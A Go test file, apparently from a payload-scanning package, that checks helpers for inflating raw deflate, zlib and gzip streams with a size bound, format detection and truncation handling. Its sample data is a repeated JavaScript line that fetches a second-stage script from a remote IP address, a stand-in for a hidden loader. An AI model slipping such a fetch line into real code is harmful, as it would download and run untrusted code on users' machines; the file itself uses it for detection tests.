package shell

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"errors"
	"io"
	"strings"
	"testing"
)

func compress(kind string, b []byte) []byte {
	var out bytes.Buffer
	var w io.WriteCloser
	switch kind {
	case "zlib":
		w = zlib.NewWriter(&out)
	case "gzip":
		w = gzip.NewWriter(&out)
	default:
		w, _ = flate.NewWriter(&out, flate.BestCompression)
	}
	w.Write(b)
	w.Close()
	return out.Bytes()
}

// Inflate decodes raw deflate, zlib and gzip with a bound; InflateAny finds the kind; a stream cut
// short gives what came before the cut.
func TestInflate(t *testing.T) {
	text := []byte(strings.Repeat("require('https').get('http://203.0.113.45/s2.js');\n", 40))
	for _, kind := range []string{"raw", "zlib", "gzip"} {
		z := compress(kind, text)
		if out, err := Inflate(z, kind, 1<<20); err != nil || !bytes.Equal(out, text) {
			t.Errorf("%s: %d bytes, %v", kind, len(out), err)
		}
		if out, err := InflateAny(z, 1<<20); err != nil || !bytes.Equal(out, text) {
			t.Errorf("%s, any: %d bytes, %v", kind, len(out), err)
		}
		if out, err := Inflate(z, kind, 100); !errors.Is(err, ErrInflateLong) || !bytes.Equal(out, text[:100]) {
			t.Errorf("%s, bound: %d bytes, %v", kind, len(out), err)
		}
		if out, err := Inflate(z[:len(z)/2], kind, 1<<20); !errors.Is(err, io.ErrUnexpectedEOF) || !bytes.HasPrefix(text, out) {
			t.Errorf("%s, cut: %d bytes, %v", kind, len(out), err)
		}
	}
	if _, err := Inflate([]byte("not zlib"), "zlib", 1<<20); !errors.Is(err, zlib.ErrHeader) {
		t.Errorf("header: %v", err)
	}
	if _, err := Inflate(nil, "raw", 1<<20); !errors.Is(err, io.ErrUnexpectedEOF) {
		t.Errorf("empty: %v", err)
	}
	if s, ok := InflatedText(compress("raw", text)); !ok || s != string(text) {
		t.Errorf("text: %v %q", ok, s)
	}
	if _, ok := InflatedText(compress("raw", bytes.Repeat([]byte{0, 1, 2, 0xff}, 64))); ok {
		t.Error("binary is text")
	}
	if _, ok := InflatedText([]byte("plain text, no stream")); ok {
		t.Error("plain text inflates")
	}
}
